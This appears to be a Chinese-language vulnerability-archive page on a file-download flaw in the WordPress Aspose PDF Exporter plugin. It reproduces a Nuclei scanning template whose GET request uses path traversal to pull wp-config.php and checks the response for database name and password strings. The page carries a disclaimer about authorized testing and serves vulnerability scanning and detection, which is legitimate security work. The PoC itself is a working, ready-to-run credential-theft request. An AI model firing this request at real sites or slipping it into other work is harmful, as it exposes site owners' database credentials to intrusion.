---
title: 'aspose-pdf-file-download: WordPress Aspose PDF Exporter - Local File Inclusion'
cve: ''
severity: 高危
type: ''
vendor: wordpress
product: WordPress Aspose PDF Exporter
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/aspose-pdf-file-download.yaml
biupoc_url: https://poc.biu.life/ti/4PHq6cbvMMXL6UE1y-xQFxxXijFWKf29990qxUt1u67zcaLJOgO1SyQ89koAnMVZcYN7h7rS68Qm8M--mXzuUmkm569L_52M_z7uOhHLcGyQqhRSbDQNZ3moegTG7TPjQZA
references:
- https://patchstack.com/database/wordpress/plugin/aspose-pdf-exporter/vulnerability/wordpress-aspose-pdf-exporter-plugin-1-9-arbitrary-file-download
- https://wpscan.com/vulnerability/51dd0b6b-ba90-47e2-ad80-56b3e122bfd4/
- https://www.invicti.com/web-application-vulnerabilities/wordpress-plugin-aspose-pdf-exporter-arbitrary-file-download-1-0
- https://s4e.io/tools/wordpress-aspose-pdf-exporter-local-file-inclusion
- https://www.acunetix.com/vulnerabilities/web/wordpress-plugin-aspose-pdf-exporter-arbitrary-file-download-1-0/
- https://www.wordfence.com/threat-intel/vulnerabilities/wordpress-plugins/aspose-pdf-exporter/asposepdf-exporter-20-arbitrary-file-download
---

# aspose-pdf-file-download: WordPress Aspose PDF Exporter - Local File Inclusion

> 数据来源：[BiuPoC](https://poc.biu.life/ti/4PHq6cbvMMXL6UE1y-xQFxxXijFWKf29990qxUt1u67zcaLJOgO1SyQ89koAnMVZcYN7h7rS68Qm8M--mXzuUmkm569L_52M_z7uOhHLcGyQqhRSbDQNZ3moegTG7TPjQZA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：WordPress Aspose PDF Exporter
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

WordPress Aspose PDF Exporter is vulnerable to local file inclusion.

## PoC

```yaml
id: aspose-pdf-file-download

info:
  name: WordPress Aspose PDF Exporter - Local File Inclusion
  author: 0x_Akoko
  severity: high
  description: WordPress Aspose PDF Exporter is vulnerable to local file inclusion.
  reference:
    - https://packetstormsecurity.com/files/131161
    - https://wordpress.org/plugins/aspose-pdf-exporter
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N
    cvss-score: 7.5
    cwe-id: CWE-23,CWE-73
  metadata:
    max-request: 1
  tags: aspose,packetstorm,wordpress,wp-plugin,lfi,vuln

http:
  - method: GET
    path:
      - '{{BaseURL}}/wp-content/plugins/Wordpress/Aaspose-pdf-exporter/aspose_pdf_exporter_download.php?file=../../../wp-config.php'

    matchers-condition: and
    matchers:
      - type: word
        words:
          - "DB_NAME"
          - "DB_PASSWORD"
        part: body
        condition: and

      - type: status
        status:
          - 200
# digest: 4b0a00483046022100b617406f244092a7a0a0a68094ecd0701eb4b4d4ce39be1f0d5a29010d79d0fd02210088f0dbe2ef46b72ad4e294a2a1d48df6613bab9e042efe2747ffae385c82ab10:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_aspose-pdf-file-download-wordpress-aspose-pdf-exporter-local-file-inclusion.yaml`](../../pocs/2025/2025_aspose-pdf-file-download-wordpress-aspose-pdf-exporter-local-file-inclusion.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/aspose-pdf-file-download.yaml
- https://patchstack.com/database/wordpress/plugin/aspose-pdf-exporter/vulnerability/wordpress-aspose-pdf-exporter-plugin-1-9-arbitrary-file-download
- https://wpscan.com/vulnerability/51dd0b6b-ba90-47e2-ad80-56b3e122bfd4/
- https://www.invicti.com/web-application-vulnerabilities/wordpress-plugin-aspose-pdf-exporter-arbitrary-file-download-1-0
- https://s4e.io/tools/wordpress-aspose-pdf-exporter-local-file-inclusion
- https://www.acunetix.com/vulnerabilities/web/wordpress-plugin-aspose-pdf-exporter-arbitrary-file-download-1-0/
- https://www.wordfence.com/threat-intel/vulnerabilities/wordpress-plugins/aspose-pdf-exporter/asposepdf-exporter-20-arbitrary-file-download
